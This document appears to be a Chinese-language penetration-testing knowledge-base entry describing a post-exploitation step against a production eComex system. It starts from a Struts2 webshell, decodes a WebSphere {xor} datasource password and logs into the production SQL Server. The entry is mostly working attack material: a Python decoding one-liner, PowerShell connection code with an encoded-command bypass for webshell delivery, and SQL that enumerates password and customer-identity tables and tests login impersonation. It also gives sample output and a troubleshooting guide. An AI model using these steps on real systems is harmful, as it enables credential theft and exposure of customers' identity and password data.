# eComex 生产 SQL Server 数据源账号：{xor} 口令还原 → 只读登录 → 业务库/客户身份面枚举

> 定位：本条是「配置文件泄露」的下一阶段。上一条（kb id=1087）只证明 `{xor}` 可逆、得到口令候选，
> 明确写着"未连接 DB、登录成功才算数"。本条把这句话做完了：**登录成功、判权、库表枚举**。

## 0. 攻击链位置

```
公网 https://<HOST>/eComexWEB/login.action
   └─ Struts2 S2-016 (CVE-2013-2251) → JSP WebShell on <APP_HOST>   [kb id=1083]
        ├─ 读 eComexTRN WebSphere profile → JDBC 坐标 + {xor} 口令      [kb id=1087]
        └─ 【本条】还原口令 → 登录 <DB_HOST>:1433/comex → 只读枚举业务库
```

## 1. 前置条件（缺一不可）

1. 已在部署 eComexWEB 的 Windows/WebSphere 主机上有命令执行（本例：域服务账号身份的低权 JSP WebShell）。
2. 同机存在独立的 WebSphere profile `eComexTRN`（TrxAdapter 交易适配层），其
   `config/cells/<CELL>/nodes/eComexTRN/servers/server1/resources.xml` 对该账号可读。
   该文件里 `jndiName` 为 `<DS_NAME>` 的数据源有：
   ```
   <resourceProperties ... name="username"     ... value="<DB_USER>"/>
   <resourceProperties ... name="password"     ... value="{xor}<B64>"/>
   <resourceProperties ... name="databaseName" ... value="<DB_NAME>"/>
   ```
3. 落地主机到 `<DB_HOST>:1433` 网络可达 —— 最省事的判据是主机上已有应用自身的
   `ESTABLISHED` 连接（`netstat -ano | findstr 1433`），说明不是靠运气打通网络。
4. 目标主机**未必有 sqlcmd**，优先用 PowerShell 内建 `System.Data.SqlClient`。

## 2. 还原 {xor}（WebSphere 专有可逆混淆，不是哈希）

```python
import base64
v = "<resources.xml 中 value，去掉 {xor} 前缀>"
print(bytes(b ^ 0x5F for b in base64.b64decode(v)).decode('latin1'))
```

判据：输出全可打印 ASCII、长度合理。失败原因：漏去 `{xor}` / XOR 键写成 0x00 或 0xFF /
base64 串被换行截断。

## 3. 单次登录 + 判权（一条命令定生死）

```powershell
$cs='Server=<DB_HOST>,1433;User ID=<DB_USER>;Password=<PASS>;Connect Timeout=10'
$c=New-Object System.Data.SqlClient.SqlConnection $cs
$c.Open()
$cmd=$c.CreateCommand()
$cmd.CommandText="SELECT @@VERSION; SELECT SUSER_SNAME(),IS_SRVROLEMEMBER('sysadmin'),DB_NAME();"
$r=$cmd.ExecuteReader()
while($r.Read()){ $r.GetValue(0) }
$c.Close()
```

命令通道只吃一行、且不转义引号时，把整段转 UTF-16LE base64：

```powershell
powershell -NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand <B64_OF_ABOVE>
```

实测回显（脱敏后）：

```
Microsoft SQL Server 2017 (RTM-CU31-GDR) (KB5068402) - 14.0.3515.1 (X64)
  ... Enterprise Edition ... on Windows Server 2016 Standard (Build 14393)
WHO <DB_USER>   ADM 0   DB <DB_NAME>
```

**负控**：把口令换成任意错误值，返回 `Login failed for user '<DB_USER>'`。
正控有版本串、负控有 18456 —— 两边都拿到，才能断言"该口令可用"，否则可能只是连接被中间层截获。

## 4. 影响面枚举（全部 SELECT，零写入）

```sql
-- 实例内可见库清单
SELECT name FROM sys.databases;
-- 实测：master, tempdb, model, msdb, SqlMant, comex

-- 该账号在库内的真实权限（比 IS_SRVROLEMEMBER 更细）
SELECT * FROM fn_my_permissions(NULL,'DATABASE');

-- 找口令面 / 客户身份面（业务系统命名很直白，中文/西语场景同样适用）
SELECT TABLE_NAME FROM <DB>.INFORMATION_SCHEMA.TABLES
 WHERE TABLE_NAME LIKE '%usu%' OR TABLE_NAME LIKE '%pass%'
    OR TABLE_NAME LIKE '%clave%' OR TABLE_NAME LIKE '%cuit%'
    OR TABLE_NAME LIKE '%seg%';

-- 实测命中：
--   cetpassec, cetgruposclaves            ← 口令 / 密钥组
--   cetnomarcuit, cetnomarcuit2,
--   cevnegcuit, cevnegcuit_bulk, cevnegcuit_char
--                                          ← 客户 CUIT 与内部编号映射
--   cetbcracodseg, cetbcralistacodseg      ← 分支/编码分段
```

非 sysadmin 也要继续试的三件事（只读、不改配置）：

```sql
-- 1) 能否借别人的身份执行
SELECT name, type_desc FROM sys.server_principals WHERE type IN ('S','U');
SELECT ORIGINAL_LOGIN();
-- 已知目标登录时：EXECUTE AS LOGIN = '<login>' → SELECT SUSER_SNAME()，看是否成功
-- 2) 链接服务器（应用系统常见跨库/跨主机）
EXEC sp_linkedservers;
-- 3) 数据库角色
SELECT r.name, m.name FROM sys.database_role_members rm
 JOIN sys.database_principals r ON r.principal_id=rm.role_principal_id
 JOIN sys.database_principals m ON m.principal_id=rm.member_principal_id;
```

## 5. 这条为什么值 high

- 它不是"配置文件里有串字符"，而是**可用的生产业务库登录凭据**：版本、库名、表名全部有回显。
- 拿到它的成本极低：应用主机上一个命令执行 + 一次 `findstr` + 一行 Python。
- 数据库里同时存在**口令面**（cetpassec / cetgruposclaves）与**客户身份面**
  （cetnomarcuit* / cevnegcuit*，CUIT ↔ 内部编号）。这两者结合，再加上 eComexWEB 侧
  只要任意真实 `Nro Cliente` 就能取数的数据面（kb id=1080），即可把"客户"和"客户的口令/身份"
  在离线侧关联起来 —— 无需在线上做任何写操作或爆破。
- 注意定性口径：账号 `ADM 0`（非 sysadmin），因此**不能**声称 xp_cmdshell / 提权 / 命令执行；
  危害是"生产业务库数据面只读泄露"，不是"数据库主机控制"。

## 6. 收尾与合规

- 全程只读：仅 `SELECT` / 系统视图 / `fn_my_permissions`，不 UPDATE、不导全量、不 DROP。
- 输出到报告前，口令列必须打码；客户 CUIT 只做计数与抽样证明，不整表落地。
- 回显文件按靶标分目录保存（本例 `/opt/artex/data/tasks/3/i26441/`），便于报告引用。

## 7. 失败排查速查

| 现象 | 常见原因 | 处理 |
|---|---|---|
| `Login failed for user` | 口令错 / 账号已改密 / 读的不是同一 JNDI 数据源 | 回查 context.xml 的 `jdbc/<DS>` 与 resources.xml 的 jndiName 是否对应；换错口令复现 18456 以确认判据 |
| 连接超时 | 落地主机到 DB 不通，或只是公网不可达 | `netstat -ano | findstr 1433` 看应用自身是否有 ESTABLISHED；有则改从落地主机发起 |
| `Cannot open database "<DB>" requested by the login` | 账号默认库不是目标库 | 显式 `Database=<DB>` 或 `SELECT * FROM <DB>.dbo.<table>` |
| 命令返回空 / 被截断 | 通道按 cmd 拼接，反斜杠/引号/换行被吃 | 用 `-EncodedCommand` 单行投递；SQL 写成一行无引号 |
| `IS_SRVROLEMEMBER` 为 0 就想放弃 | 误判"没权限" | 应用数据源账号通常有 db_datareader；用 `fn_my_permissions` 看真实权限 |